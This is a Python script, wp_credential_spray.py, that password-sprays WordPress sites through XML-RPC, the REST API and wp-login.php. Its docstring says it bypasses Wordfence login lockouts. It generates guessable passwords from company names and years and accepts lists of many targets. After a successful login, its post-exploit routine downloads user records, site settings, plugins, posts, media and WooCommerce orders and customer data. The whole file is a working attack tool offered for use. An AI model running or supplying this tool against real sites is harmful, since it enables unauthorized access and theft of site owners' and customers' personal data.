#!/usr/bin/env python3
"""
wp_credential_spray.py
WordPress credential spray via wp-login.php and XML-RPC.

Bypasses Wordfence login lockout by targeting xmlrpc.php (not counted toward
login attempt limits by default). Falls back to wp-login.php form submission
with session cookie handling.

Usage:
    # Spray one target
    python wp_credential_spray.py -t https://example.com -u users.txt -p passwords.txt

    # Spray multiple targets from CSV (domain,user,password_hint)
    python wp_credential_spray.py -l targets.csv -p rockyou_top1000.txt

    # Use built-in common password list
    python wp_credential_spray.py -t https://example.com -u users.txt --common-passwords

    # OSINT-assisted: generate passwords from company name
    python wp_credential_spray.py -t https://example.com -u users.txt --company "Acme Corp" --year 2025
"""
import argparse, base64, csv, json, sys, time
from datetime import datetime
from pathlib import Path

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    sys.exit("pip install requests")

TIMEOUT = 15
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

COMMON_PASSWORDS = [
    "Password1", "Password123", "Welcome1", "Admin@123",
    "P@ssword1", "P@ssw0rd", "Passw0rd1", "password123",
    "Summer2024!", "Winter2024!", "Spring2025!", "Fall2024!",
    "January2025", "February2025", "March2025", "April2025",
    "Tax2024!", "Admin2024!", "Login2024!", "Secure2024!",
    "123456Aa!", "1qaz@WSX", "qwerty123!", "letmein1!",
]


def generate_company_passwords(company: str, year: int) -> list:
    """Generate password candidates from company name and year."""
    name = company.strip()
    word = name.replace(" ", "").replace("-", "").replace(".", "")
    word_cap = word.capitalize()
    passwords = []
    for y in [year, year - 1]:
        passwords += [
            f"{word_cap}{y}", f"{word_cap}@{y}", f"{word_cap}!{y}",
            f"{word_cap}{y}!", f"{word}{y}", f"{word}@{y}",
            f"{word_cap}1", f"{word_cap}1!", f"{word_cap}123",
            f"{word_cap}#1", f"{word_cap}_{y}",
        ]
    return list(dict.fromkeys(passwords))


def try_wplogin(base: str, user: str, password: str, session) -> bool:
    """Submit credentials via wp-login.php form."""
    login_url = f"{base}/wp-login.php"
    admin_url = f"{base}/wp-admin/"
    try:
        session.get(login_url, timeout=TIMEOUT)  # get cookies
        r = session.post(
            login_url,
            data={"log": user, "pwd": password, "wp-submit": "Log In",
                  "redirect_to": admin_url, "testcookie": "1"},
            cookies={"wordpress_test_cookie": "WP Cookie check"},
            allow_redirects=False, timeout=TIMEOUT,
        )
        if r.status_code in (301, 302):
            loc = r.headers.get("Location", "")
            if "wp-admin" in loc and "loggedout" not in loc and "reauth" not in loc:
                # Confirm dashboard loads
                r2 = session.get(admin_url, timeout=TIMEOUT, allow_redirects=True)
                if r2.status_code == 200 and "login" not in r2.url:
                    return any(k in r2.text for k in ["adminmenu", "wp-admin-bar", "howdy,", "Screen Options"])
    except Exception:
        pass
    return False


def try_xmlrpc(base: str, user: str, password: str, session) -> bool:
    """Try credentials via XML-RPC (bypasses some rate-limit plugins)."""
    payload = (
        '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName>'
        f'<params><param><value><string>{user}</string></value></param>'
        f'<param><value><string>{password}</string></value></param>'
        "</params></methodCall>"
    )
    try:
        r = session.post(f"{base}/xmlrpc.php",
                         data=payload, headers={"Content-Type": "text/xml"}, timeout=TIMEOUT)
        if r.status_code == 200 and "<fault>" not in r.text:
            if "<array>" in r.text or "<struct>" in r.text:
                return True
    except Exception:
        pass
    return False


def try_rest_api(base: str, user: str, password: str, session) -> dict | None:
    """Try Basic auth against WP REST API /users/me."""
    creds = base64.b64encode(f"{user}:{password}".encode()).decode()
    try:
        r = session.get(f"{base}/wp-json/wp/v2/users/me",
                        headers={"Authorization": f"Basic {creds}"}, timeout=TIMEOUT)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def post_exploit(base: str, domain: str, user: str, password: str, out_dir: Path):
    """Extract data with valid credentials."""
    print(f"\n  [POST-EXPLOIT] Authenticated as {user}")
    creds = base64.b64encode(f"{user}:{password}".encode()).decode()
    headers = {"Authorization": f"Basic {creds}"}
    session = requests.Session()
    session.verify = False
    session.headers["User-Agent"] = UA

    endpoints = {
        "users":    f"{base}/wp-json/wp/v2/users?context=edit&per_page=100",
        "settings": f"{base}/wp-json/wp/v2/settings",
        "plugins":  f"{base}/wp-json/wp/v2/plugins?context=edit",
        "posts":    f"{base}/wp-json/wp/v2/posts?status=any&per_page=100&context=edit",
        "media":    f"{base}/wp-json/wp/v2/media?per_page=100&context=edit",
        "woo_orders":   f"{base}/wp-json/wc/v3/orders?per_page=50",
        "woo_customers":f"{base}/wp-json/wc/v3/customers?per_page=50",
    }
    out_dir.mkdir(parents=True, exist_ok=True)
    for name, url in endpoints.items():
        try:
            r = session.get(url, headers=headers, timeout=TIMEOUT)
            if r.status_code == 200:
                data = r.json()
                count = len(data) if isinstance(data, list) else "dict"
                print(f"    {name}: {count} records")
                (out_dir / f"{domain}_{name}.json").write_text(json.dumps(data, indent=2))
        except Exception:
            pass


def spray_target(base: str, users: list, passwords: list,
                 xmlrpc: bool, out_dir: Path, delay: float) -> list:
    domain = base.replace("https://","").replace("http://","").strip("/")
    print(f"\n{'='*65}\n[*] Target: {base}")
    print(f"[*] Users: {len(users)} | Passwords: {len(passwords)} | xmlrpc: {xmlrpc}")
    successes = []

    # Preflight checks
    session = requests.Session()
    session.verify = False
    session.headers["User-Agent"] = UA

    xmlrpc_ok = False
    if xmlrpc:
        try:
            r = session.get(f"{base}/xmlrpc.php", timeout=TIMEOUT)
            xmlrpc_ok = r.status_code == 200 and "XML-RPC" in r.text
            print(f"  XML-RPC: {'enabled' if xmlrpc_ok else 'disabled/not found'}")
        except Exception:
            pass

    for pwd in passwords:
        for user in users:
            time.sleep(delay)
            result = None

            # Try xmlrpc first (harder to rate-limit)
            if xmlrpc_ok:
                if try_xmlrpc(base, user, pwd, session):
                    result = "xmlrpc"

            # Fallback: REST API Basic auth
            if not result:
                data = try_rest_api(base, user, pwd, session)
                if data:
                    result = "rest_api"

            # Fallback: wp-login.php
            if not result:
                fresh = requests.Session()
                fresh.verify = False
                fresh.headers["User-Agent"] = UA
                if try_wplogin(base, user, pwd, fresh):
                    result = "wp_login"

            if result:
                print(f"\n  [!!!] SUCCESS via {result}: {user}:{pwd}")
                entry = {"domain": domain, "user": user, "password": pwd, "method": result}
                successes.append(entry)
                post_exploit(base, domain, user, pwd, out_dir / domain)
                # Save immediately
                (out_dir / f"{domain}_creds.json").write_text(json.dumps(successes, indent=2))
            else:
                print(f"  [-] {user}:{pwd}  fail", end="\r")

    return successes


def main():
    ap = argparse.ArgumentParser(
        description="WordPress credential spray — xmlrpc / REST API / wp-login.php"
    )
    ap.add_argument("-t", "--target",  help="Single target URL")
    ap.add_argument("-l", "--list",    help="CSV file: url,user1|user2,password_hint (optional)")
    ap.add_argument("-u", "--users",   help="File with one username/email per line")
    ap.add_argument("-p", "--passwords", help="File with one password per line")
    ap.add_argument("--common-passwords", action="store_true",
                    help="Use built-in common password list")
    ap.add_argument("--company", help="Company name for OSINT-generated passwords")
    ap.add_argument("--year", type=int, default=datetime.now().year,
                    help="Base year for generated passwords (default: current year)")
    ap.add_argument("--xmlrpc", action="store_true", default=True,
                    help="Attempt xmlrpc.php spray (default: True)")
    ap.add_argument("--delay", type=float, default=1.2,
                    help="Delay between attempts in seconds (default: 1.2)")
    ap.add_argument("--out", default="wp_spray_results", help="Output directory")
    args = ap.parse_args()

    if not args.target and not args.list:
        ap.print_help(); sys.exit(1)

    # Build password list
    passwords = []
    if args.passwords:
        passwords += Path(args.passwords).read_text().splitlines()
    if args.common_passwords:
        passwords += COMMON_PASSWORDS
    if args.company:
        passwords += generate_company_passwords(args.company, args.year)
    if not passwords:
        passwords = COMMON_PASSWORDS

    out_dir = Path(args.out)
    out_dir.mkdir(parents=True, exist_ok=True)
    all_successes = []

    # Single target
    if args.target:
        users = Path(args.users).read_text().splitlines() if args.users else ["admin"]
        results = spray_target(args.target.rstrip("/"), users, passwords,
                               args.xmlrpc, out_dir, args.delay)
        all_successes.extend(results)

    # Multi-target from CSV
    if args.list:
        with open(args.list) as f:
            for row in csv.DictReader(f):
                url = row.get("url", row.get("domain", "")).strip().rstrip("/")
                if not url.startswith("http"):
                    url = "https://" + url
                users = row.get("users", "admin").split("|")
                if args.users:
                    users = Path(args.users).read_text().splitlines()
                results = spray_target(url, users, passwords, args.xmlrpc, out_dir, args.delay)
                all_successes.extend(results)

    # Final summary
    print(f"\n{'='*65}")
    print(f"[*] SPRAY COMPLETE — {len(all_successes)} valid credential(s) found")
    for s in all_successes:
        print(f"  [+] {s['domain']} | {s['user']} : {s['password']} ({s['method']})")

    (out_dir / "spray_summary.json").write_text(json.dumps(all_successes, indent=2))
    print(f"  Saved: {out_dir}/spray_summary.json")


if __name__ == "__main__":
    main()
